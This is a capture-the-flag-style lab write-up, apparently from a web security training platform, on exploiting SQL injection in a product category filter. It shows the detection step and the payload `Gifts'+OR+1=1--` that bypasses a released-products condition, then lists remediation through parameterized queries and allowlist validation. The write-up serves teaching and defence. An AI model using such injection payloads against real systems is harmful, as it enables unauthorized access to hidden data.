
# LAB-01: SQL Injection in WHERE Clause Allowing Retrieval of Hidden Data

**Difficulty:** Apprentice | **Category:** In-Band SQL Injection  
**Tools:** Burp Suite Proxy, Burp Repeater  

---

## 1. Objective
Exploit a SQL injection vulnerability in the product category filter to display unreleased products hidden from normal users.

## 2. Reconnaissance & Detection
1. Intercepted the category filter request in **Burp Suite Proxy**:
   ```http
   GET /filter?category=Gifts HTTP/1.1
   Host: <LAB-ID>.web-security-academy.net
   ```
2. Sent the request to **Burp Repeater** and injected a single quote (`'`) into the `category` parameter (`Gifts'`).
3. The server returned an `HTTP 500 Internal Server Error`, confirming that user input is concatenated directly into the SQL query without sanitization.

## 3. Exploitation
The underlying SQL query filters items using both `category` and `released = 1`:
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

To bypass the `released = 1` condition, I modified the parameter to inject a true condition and comment out the rest of the query:
```http
GET /filter?category=Gifts'+OR+1=1-- HTTP/1.1
```

The resulting query evaluated as:
```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```
Sending this payload returned all released and unreleased products, solving the lab.

## 4. Remediation (Blue Team Defense)
- **Parameterized Queries:** Use prepared statements with bound parameters so user input is never interpreted as SQL commands.
- **Allowlist Validation:** Validate the `category` parameter against a strict list of known product categories before querying the database.
